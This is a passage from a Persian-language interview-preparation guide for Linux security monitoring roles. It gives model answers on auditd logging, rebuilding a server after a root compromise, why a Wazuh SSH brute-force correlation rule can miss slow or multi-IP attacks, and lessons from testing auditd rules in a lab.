- مدیریت مرکزی: rules.d از طریق Ansible یا مشابه، و تست مثبت برای هر key بعد از rollout.

**آنچه مصاحبه‌گر می‌سنجد** : trade-off بین دید و هزینه، و فکر کردن به عملیات، نه فقط rule.

**جواب ضعیف** : «همهٔ syscallها را ثبت می‌کنیم.» هم دیسک و هم SIEM را پر می‌کند و احتمالاً event گم می‌شود.

**سؤال پیگیری** : «اگر auditd روی یک سرور ساکت شد؟»
جواب کوتاه : ‏SIEM باید «نبودن event» از یک host را alert کند، و rule مربوط به تغییر audit (مثل 100216 و 100217) را دارم.

### پرسش 11 : پاک کردن به‌جای rebuild (L3)

**جواب نمونه** :
- بعد از root، هیچ چیزی روی سرور قابل اعتماد نیست: binaryها، kernel module، لاگ‌ها.
- توصیهٔ من rebuild از image سالم و برگرداندن داده از backup قبل از نفوذ است، همراه با rotate کردن همهٔ credentialهایی که روی سرور بود.
- اگر client به دلیل کسب‌وکار پاک کردن را انتخاب کند: ریسک را کتبی ثبت می‌کنم، `dpkg --verify` یا `rpm -Va`، چک module و ld.so.preload، monitoring تشدیدشده برای چند هفته، و برنامهٔ rebuild در اولین فرصت.

**آنچه مصاحبه‌گر می‌سنجد** : صداقت حرفه‌ای با client و شناخت ریسک باقی‌مانده.

**جواب ضعیف** : «persistenceها را پاک می‌کنم و تمام.» فرض می‌کند همه را پیدا کرده‌اید.

**سؤال پیگیری** : «client می‌پرسد مطمئنی چیزی نمانده؟»
جواب کوتاه : نه، و هیچ‌کس نمی‌تواند بعد از root مطمئن باشد. می‌توانم بگویم چه چیزهایی را چک کردم و چه monitoringی گذاشتم.

### پرسش 12 : ‏detection مربوط به brute force و موفقیت که کار نکرد (L3)

**جواب نمونه** :
- پنجرهٔ زمانی: rule 40112 در Wazuh 240 ثانیه است. مهاجم صبور بعداً login می‌کند.
- چند IP: اگر failureها از چند IP باشند و موفقیت از IP دیگر، `same_source_ip` match نمی‌کند.
- آستانه: کمتر از 8 تلاش در 120 ثانیه (password spraying آرام) هیچ alert مربوط به failure نمی‌سازد.
- منبع لاگ: اگر auth.log و journald هر دو خوانده شوند، تکرار؛ اگر هیچ‌کدام درست نرسد، سکوت.
- اسم برنامه: OpenSSH 9.8 به بعد بخشی از لاگ‌ها را با sshd-session می‌نویسد. ruleهای دست‌ساز با اسم دقیق sshd آن‌ها را نمی‌بینند.
- درمان: پنجرهٔ طولانی‌تر (100220)، correlation روی کاربر به‌جای IP، alert برای password login از segmentهای غیرمجاز (100221)، و تست با شبیه‌سازی.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه منطق correlation را می‌فهمید و می‌دانید مهاجم دور آن کار می‌کند.

**جواب ضعیف** : «threshold را پایین می‌آورم.» فقط false positive را زیاد می‌کند و مشکل پنجره و IP را حل نمی‌کند.

**سؤال پیگیری** : «بهترین کنترل پیشگیرانه چیست؟»
جواب کوتاه : خاموش کردن password authentication برای SSH و محدود کردن دسترسی شبکه به 22. بعد از آن brute force عملاً بی‌اثر است.

### پرسش 13 : تجربه از lab

**جواب نمونه** (از همین فصل) :
- یک watch روی chattr با key جدا نوشتم و rule را load کردم. alert نیامد.
- در ausearch دیدم اجرای chattr با key مربوط به rule کلی execve ثبت شده.
- فهمیدم در auditd اولین rule که match کند برنده است. watch را بالای rule کلی گذاشتم و تست مثبت گرفتم.
- مورد دوم: load فایل rules در وسط متوقف شد، چون parent پوشهٔ `/etc/udev/rules.d` وجود نداشت. `-c` گذاشتم و تعداد ruleها را بعد از load می‌شمارم.
- درس: rule load شده یعنی rule نوشته شده، نه rule کارکرده.

**آنچه مصاحبه‌گر می‌سنجد** : کار عملی واقعی و عادت تست کردن.

**جواب ضعیف** : «ruleها را از GitHub برداشتم و کار کرد.» یعنی هیچ‌وقت چک نکرده‌اید.

**سؤال پیگیری** : «چطور می‌فهمی یک rule در production کار نمی‌کند؟»
جواب کوتاه : برای هر rule یک تست مثبت دوره‌ای (مثلاً با Atomic Red Team در فصل‌های بعد) و alert روی نبودن event از host.
